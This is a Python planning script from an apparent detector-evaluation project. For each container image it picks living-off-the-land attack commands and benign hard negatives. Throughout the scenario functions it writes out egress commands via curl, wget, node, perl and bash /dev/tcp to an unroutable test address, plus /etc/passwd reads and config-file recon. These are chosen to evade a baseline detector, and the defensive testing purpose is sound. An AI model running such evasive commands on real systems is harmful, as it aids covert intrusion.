#!/usr/bin/env python3
"""Plan batch 8's per-image scenarios from each image's measured baseline.

Batch 8 holds the images constant and varies the scenarios (see
docs/research/adversarial-scenarios.md and the batch 8 design). Unlike batches
1-7, whose abnormal/hard-negative scripts are the same string on every image,
batch 8's new scenarios are chosen per image so that:

  - living-off-the-land (LOTL) abnormals use only a binary ALREADY in that
    image's baseline -- the detector is expected to miss them, because
    POR-DET-004 ("a non-shell executable absent from the digest baseline")
    cannot fire on a baseline-present binary;
  - novel-exec hard negatives use a benign action whose binary is ABSENT from
    the baseline -- the detector is expected to flag them, a false positive, by
    the same novelty mechanism.

This script reads datasets/runtime/raw/<key>/baseline.json (BOTH the
process_name and executable categorical distributions -- pg_isready runs as
/usr/bin/perl, invisible in process_name alone), the recipe's health command,
and datasets/runtime/batch8-tool-inventory.json (which candidate tools each image
actually ships; a tool absent from the baseline may also be absent from the image,
as ps is from postgres:10),
decides each scenario's concrete command, and records why the chosen binary is
in the baseline: "health-probe" (our Docker --health-cmd put it there),
"entrypoint" (an image start-up helper) or "application". It is read-only on the
dataset: it writes only datasets/runtime/batch8-scenario-plan.json.

A scenario an image cannot support (no net tool in the baseline, no interpreter,
no absent tool to borrow) is recorded available=false with the reason, never
invented -- the gap stays visible in the plan the way a 127 exit stays visible
in the data.

Nothing here runs a container or touches Porygon; the inventory is recorded
beforehand by check_scenarios_batch8.py --inventory. The runner consumes the plan
later; building the plan is deliberately separate so it can be reviewed first.

    python3 scripts/runtime/plan_scenarios_batch8.py            # write the plan
    python3 scripts/runtime/plan_scenarios_batch8.py --summary  # coverage only
"""
from __future__ import annotations

import argparse
import json
import sys
from pathlib import Path
from typing import Any

sys.path.insert(0, str(Path(__file__).resolve().parent))
from recipes import BATCH8_PANEL, RECIPES  # noqa: E402
from rt_common import RAW_ROOT, RUNTIME_ROOT, read_json, utc_now  # noqa: E402

# The 30 reused images, spanning the health-binary families and both populations
# (probe-dominated >=80% vs genuine-activity <50%). Every one is already collected,
# so the planner needs no prefetch and no new recipe. The list lives in recipes.py
# (BATCH8_PANEL, in queue order) so the planner and the runner cannot disagree on it.
PANEL = BATCH8_PANEL

# Unreachable targets, reused from the batch 1-7 network scenarios so Falco matches
# the same addresses (scenarios.FALCO_PROBES).
EGRESS_HOST = "203.0.113.1"      # TEST-NET-3, never routable
CONNECT_HOST = "10.255.255.1"    # unreachable on the --internal network
CONNECT_PORT = 4444

# Start-up helpers: present in a baseline because the image's entrypoint ran them,
# not because the application serves with them. Used only to label provenance.
ENTRYPOINT_HELPERS = {
    "grep", "head", "mkdir", "rm", "find", "dirname", "sed", "chmod", "chown", "cp",
    "gosu", "su-exec", "dumb-init", "tini", "setpriv", "env", "awk", "mawk", "ls",
    "date", "touch", "mv", "basename", "realpath", "stat", "getconf", "ldd", "wc",
    "tr", "hostname", "logger", "sort", "expr", "chown", "cut", "readlink", "sleep",
    "id", "whoami", "sh", "bash", "dash", "docker-entrypoi", "entrypoint.sh",
}

# Interpreters a LOTL action can hide inside (baseline-present), most-preferred first.
INTERPRETERS = ["node", "php", "python3", "python", "ruby", "perl"]
# Net tools a LOTL egress can use (baseline-present), most-preferred first.
NET_TOOLS = ["curl", "wget", "node", "perl"]
# Benign admin tools a novel-exec hard negative can borrow, if ABSENT from the baseline.
NOVEL_TOOLS = ["ps", "uname", "cat", "ls", "df", "vmstat", "free", "top"]
# Package tools a novel package-query hard negative can use, with their listing command.
# apk --no-network: a stale index otherwise makes `apk info` fetch APKINDEX (DNS + HTTP for
# ~10 s on gitea), which would put network activity inside a benign, normal-labelled window.
PKG_COMMANDS = {"dpkg": "dpkg -l", "apk": "apk --no-network info", "rpm": "rpm -qa"}
PKG_TOOLS = list(PKG_COMMANDS)
INVENTORY_PATH = RUNTIME_ROOT / "batch8-tool-inventory.json"

# Scenario catalog: id -> (name, kind, ground_truth, family). The runner assigns
# these to windows and reads each image's concrete command from the plan.
SCENARIOS = {
    "RT-AB-LOTL-EGRESS": ("egress via a baseline-present net tool", "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-RECON": ("recon via baseline-present helpers only", "abnormal", "abnormal", "lotl"),
    "RT-AB-LOTL-INTERP": ("abnormal action inside a baseline-present interpreter", "abnormal", "abnormal", "lotl"),
    "RT-AB-BUILTIN-EGRESS": ("egress via a bash /dev/tcp builtin (no exec event)", "abnormal", "abnormal", "lotl"),
    "RT-HN-NOVEL-TOOL": ("benign admin via a binary absent from the baseline", "hard_negative", "normal", "novel"),
    "RT-HN-NOVEL-PKG-QUERY": ("benign package listing via an absent package tool", "hard_negative", "normal", "novel"),
}


def baseline_palette(key: str) -> tuple[set[str], dict[str, float]]:
    """Baseline binary basenames (process_name union executable), and the executable
    distribution keyed by basename for provenance weighting."""
    baseline = read_json(RAW_ROOT / key / "baseline.json", {}) or {}
    cd = (baseline.get("features") or {}).get("categorical_distributions") or {}
    names = set(cd.get("process_name") or {})
    exe_by_base: dict[str, float] = {}
    for path, share in (cd.get("executable") or {}).items():
        exe_by_base[path.rsplit("/", 1)[-1]] = exe_by_base.get(path.rsplit("/", 1)[-1], 0.0) + float(share)
    return names | set(exe_by_base), exe_by_base


def health_binary(key: str) -> str | None:
    """The first token of the recipe's health command (the binary our probe runs)."""
    health = (RECIPES.get(key) or {}).get("health")
    if not isinstance(health, str) or not health.strip():
        return None
    token = health.split()[0]
    if token == "bash" and "/dev/tcp" in health:
        return "bash"
    return token.rsplit("/", 1)[-1]


def health_probe_executables(key: str, hbin: str | None) -> set[str]:
    """The executable basenames our health probe actually runs as, from the learning log.

    The probe's command name and its executable can differ: pg_isready is a Perl script,
    so it runs as /usr/bin/perl and drags perl -- not pg_isready -- into the baseline.
    Classifying perl there as "application" would understate the harness artefact, so the
    probe's real executables are read from the events it produced under its own name.
    """
    probe = {hbin} if hbin else set()
    if hbin:
        for event in read_json(RAW_ROOT / key / "learning-events.json", []) or []:
            if (event.get("process_name") or "") == hbin:
                executable = event.get("executable") or ""
                if executable:
                    probe.add(executable.rsplit("/", 1)[-1])
    return probe


def provenance(binary: str, probe_execs: set[str]) -> str:
    """Why `binary` is in the baseline: health-probe, entrypoint, or application."""
    if binary in probe_execs:
        return "health-probe"
    if binary in ENTRYPOINT_HELPERS:
        return "entrypoint"
    return "application"


def load_inventory() -> dict[str, Any]:
    """Per-image tool inventory; planning without it would pick tools the image lacks."""
    data = read_json(INVENTORY_PATH, None)
    if not data:
        raise SystemExit(f"{INVENTORY_PATH} is missing: run "
                         "scripts/runtime/check_scenarios_batch8.py --inventory first")
    return data["images"]


def _first_present(candidates: list[str], palette: set[str], shipped: set[str]) -> str | None:
    """A candidate in the baseline that is also on the image's PATH."""
    return next((c for c in candidates if c in palette and c in shipped), None)


def _first_absent(candidates: list[str], palette: set[str], shipped: set[str]) -> str | None:
    """A candidate ABSENT from the baseline that the image nevertheless ships."""
    return next((c for c in candidates if c not in palette and c in shipped), None)


def egress_command(tool: str) -> str:
    if tool == "curl":
        # -sS: silent, but the connect error is still printed (and recorded) on failure.
        return f"echo porygon-egress-via=curl; curl -sS -m 5 http://{EGRESS_HOST}/"
    if tool == "wget":
        return f"echo porygon-egress-via=wget; wget -q -T 5 -O- http://{EGRESS_HOST}/"
    if tool == "node":
        return ("echo porygon-egress-via=node; node -e "
                f"'require(\"http\").get({{host:\"{EGRESS_HOST}\",port:80,timeout:5000}},"
                "r=>r.resume()).on(\"error\",e=>process.stdout.write(String(e.code||e)))'")
    if tool == "perl":
        # -MIO::Socket::INET: without it perl dies on the method call before any connect.
        return ("echo porygon-egress-via=perl; perl -MIO::Socket::INET -e "
                f"'my $s=IO::Socket::INET->new(PeerAddr=>\"{EGRESS_HOST}\",PeerPort=>80,"
                "Proto=>\"tcp\",Timeout=>5) or die \"connect failed: $!\\n\";"
                f" print $s \"GET / HTTP/1.0\\r\\nHost: {EGRESS_HOST}\\r\\n\\r\\n\"; print <$s>;'")
    raise ValueError(tool)


def interp_command(interp: str) -> str:
    """A credential-read via a baseline-present interpreter (argv is new, the binary is not)."""
    reads = {
        "node": "node -e 'process.stdout.write(require(\"fs\").readFileSync(\"/etc/passwd\",\"utf8\"))'",
        "php": "php -r 'echo file_get_contents(\"/etc/passwd\");'",
        "python3": "python3 -c 'import sys;sys.stdout.write(open(\"/etc/passwd\").read())'",
        "python": "python -c 'import sys;sys.stdout.write(open(\"/etc/passwd\").read())'",
        "ruby": "ruby -e 'print File.read(\"/etc/passwd\")'",
        "perl": "perl -e 'open(F,\"<\",\"/etc/passwd\") or die; print <F>;'",
    }
    return f"echo porygon-interp-via={interp}; {reads[interp]}"


def recon_command(palette: set[str], shipped: set[str]) -> tuple[str, list[str]]:
    """Recon using only baseline-present helpers; falls back to pure shell builtins.

    Returns (command, binaries-used). A window that uses only the shell builtin path
    executes no new binary at all, which is the strongest baseline-like case.
    """
    used: list[str] = []
    parts = ["echo porygon-recon-via=lotl"]
    palette = palette & shipped
    if "id" in palette:
        parts.append("id"); used.append("id")
    if "cat" in palette:
        parts.append("cat /etc/passwd"); used.append("cat")
    elif "head" in palette:
        parts.append("head -n 50 /etc/passwd"); used.append("head")
    else:
        # No file-reader in the baseline: read /etc/passwd with the shell itself.
        parts.append('while IFS= read -r line; do echo "$line"; done < /etc/passwd')
    if "find" in palette:
        # || true: find exits 1 on unreadable directories as a non-root user, which would
        # make a recon that ran look like one that failed.
        parts.append("find / -maxdepth 2 -name '*.conf' 2>/dev/null || true"); used.append("find")
    return "; ".join(parts), used


def novel_pkg_query(palette: set[str], shipped: set[str]) -> tuple[str | None, str | None]:
    """A benign package listing whose tool is absent from the baseline but shipped."""
    tool = _first_absent(PKG_TOOLS, palette, shipped)
    return (PKG_COMMANDS[tool], tool) if tool else (None, None)


def plan_image(key: str, inv: dict[str, Any]) -> dict[str, Any]:
    recipe = RECIPES.get(key)
    if recipe is None:
        return {"error": "no recipe"}
    if key not in inv or not inv[key].get("tools"):
        return {"error": "no tool inventory"}
    shipped = set(inv[key]["present"])
    resolves = {t: v["real"] for t, v in inv[key]["tools"].items() if v}
    # perl can only do the egress if IO::Socket::INET is installed.
    net_shipped = shipped - ({"perl"} if not inv[key].get("perl_io_socket_inet") else set())
    palette, _ = baseline_palette(key)
    if not palette:
        return {"error": "no baseline on disk"}
    hbin = health_binary(key)
    probe_execs = health_probe_executables(key, hbin)
    out: dict[str, Any] = {
        "tag": recipe.get("tag"), "driver": recipe.get("driver"), "health_binary": hbin,
        "palette": sorted(palette), "scenarios": {},
    }
    s = out["scenarios"]

    # RT-AB-LOTL-EGRESS: a baseline-present net tool. perl needs IO::Socket::INET,
    # which is not provable from the baseline, so perl is used only as a last resort
    # and flagged; curl/wget/node are self-contained.
    net = _first_present(NET_TOOLS, palette, net_shipped)
    if net:
        s["RT-AB-LOTL-EGRESS"] = {"available": True, "binary": net,
                                  "provenance": provenance(net, probe_execs),
                                  "command": egress_command(net), "falco_probe": [EGRESS_HOST],
                                  "resolves_to": resolves.get(net)}
    else:
        s["RT-AB-LOTL-EGRESS"] = {"available": False,
                                  "reason": "no curl/wget/node/perl(IO::Socket::INET) both in baseline and shipped"}

    # RT-AB-LOTL-INTERP: a baseline-present interpreter.
    interp = _first_present(INTERPRETERS, palette, shipped)
    if interp:
        s["RT-AB-LOTL-INTERP"] = {"available": True, "binary": interp,
                                  "provenance": provenance(interp, probe_execs),
                                  "command": interp_command(interp), "falco_probe": ["/etc/passwd"],
                                  "resolves_to": resolves.get(interp)}
    else:
        s["RT-AB-LOTL-INTERP"] = {"available": False, "reason": "no interpreter in baseline"}

    # RT-AB-LOTL-RECON: baseline helpers only (always available -- shell is universal).
    recon_cmd, recon_used = recon_command(palette, shipped)
    s["RT-AB-LOTL-RECON"] = {"available": True, "binaries": recon_used,
                             "provenance": [provenance(b, probe_execs) for b in recon_used],
                             "builtin_only": not recon_used,
                             "command": recon_cmd, "falco_probe": ["/etc/passwd"]}

    # RT-AB-BUILTIN-EGRESS: bash /dev/tcp, a shell builtin with no exec event. Only on
    # images whose baseline has bash (verified usable on these Debian images; /dev/tcp
    # opens a real socket there).
    if "bash" in palette and "bash" in shipped:
        s["RT-AB-BUILTIN-EGRESS"] = {"available": True, "binary": "bash",
                                     "provenance": provenance("bash", probe_execs),
                                     "command": ("echo porygon-egress-via=bash-devtcp; "
                                                 f"bash -c 'exec 3<>/dev/tcp/{EGRESS_HOST}/80 && "
                                                 f"printf \"GET / HTTP/1.0\\r\\n\\r\\n\" >&3 && cat <&3' "
                                                 "2>&1 | head -n 1 || true"),
                                     "falco_probe": [EGRESS_HOST],
                                     "note": "no new exec; egress is a shell builtin"}
    else:
        s["RT-AB-BUILTIN-EGRESS"] = {"available": False, "reason": "no bash in baseline"}

    # RT-HN-NOVEL-TOOL: benign admin with a tool ABSENT from the baseline.
    novel = _first_absent(NOVEL_TOOLS, palette, shipped)
    if novel:
        benign = {"ps": "ps aux", "uname": "uname -a", "cat": "cat /etc/os-release",
                  "ls": "ls -la /", "df": "df -h", "vmstat": "vmstat", "free": "free -m",
                  "top": "top -bn1"}[novel]
        s["RT-HN-NOVEL-TOOL"] = {"available": True, "binary": novel,
                                 "command": f"echo porygon-novel-via={novel}; {benign}",
                                 "falco_probe": [novel], "resolves_to": resolves.get(novel)}
    else:
        s["RT-HN-NOVEL-TOOL"] = {"available": False,
                                 "reason": "every shipped candidate admin tool is already in the baseline"}

    # RT-HN-NOVEL-PKG-QUERY: benign package listing whose tool is absent.
    pkg_cmd, pkg_tool = novel_pkg_query(palette, shipped)
    if pkg_cmd:
        s["RT-HN-NOVEL-PKG-QUERY"] = {"available": True, "binary": pkg_tool,
                                      "command": f"echo porygon-novel-via={pkg_tool}; {pkg_cmd}",
                                      "falco_probe": [pkg_tool], "resolves_to": resolves.get(pkg_tool)}
    else:
        s["RT-HN-NOVEL-PKG-QUERY"] = {"available": False,
                                      "reason": "no package tool that is shipped yet absent from the baseline"}
    return out


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    parser.add_argument("--summary", action="store_true", help="print coverage only; do not write the plan")
    parser.add_argument("--out", default=str(RUNTIME_ROOT / "batch8-scenario-plan.json"))
    args = parser.parse_args()

    inv = load_inventory()
    per_image = {key: plan_image(key, inv) for key in PANEL}
    missing = {k: v["error"] for k, v in per_image.items() if "error" in v}

    coverage: dict[str, dict[str, int]] = {sid: {"available": 0, "unavailable": 0} for sid in SCENARIOS}
    prov: dict[str, dict[str, int]] = {sid: {} for sid in SCENARIOS}
    for info in per_image.values():
        for sid, cell in info.get("scenarios", {}).items():
            bucket = "available" if cell.get("available") else "unavailable"
            coverage[sid][bucket] += 1
            if cell.get("available"):
                p = cell.get("provenance")
                for one in (p if isinstance(p, list) else [p] if p else []):
                    prov[sid][one] = prov[sid].get(one, 0) + 1

    plan = {
        "batch": "batch8", "generated_at": utc_now(), "command_line_cap": 512,
        "panel": PANEL, "scenarios": {sid: {"name": n, "kind": k, "ground_truth": g, "family": f}
                                      for sid, (n, k, g, f) in SCENARIOS.items()},
        "per_image": per_image, "coverage": coverage, "provenance_counts": prov,
    }

    print(f"panel: {len(PANEL)} images, {len(missing)} without a baseline/recipe on disk")
    if missing:
        for k, why in missing.items():
            print(f"  MISSING {k}: {why}")
    print("\ncoverage (images where each scenario is runnable):")
    for sid in SCENARIOS:
        c = coverage[sid]
        extra = f"   provenance {prov[sid]}" if prov[sid] else ""
        print(f"  {sid:24s} {c['available']:2d}/{len(PANEL)} available{extra}")

    if args.summary:
        return 0
    Path(args.out).write_text(json.dumps(plan, indent=2), encoding="utf-8")
    print(f"\nwrote {args.out}")
    return 0 if not missing else 1


if __name__ == "__main__":
    raise SystemExit(main())
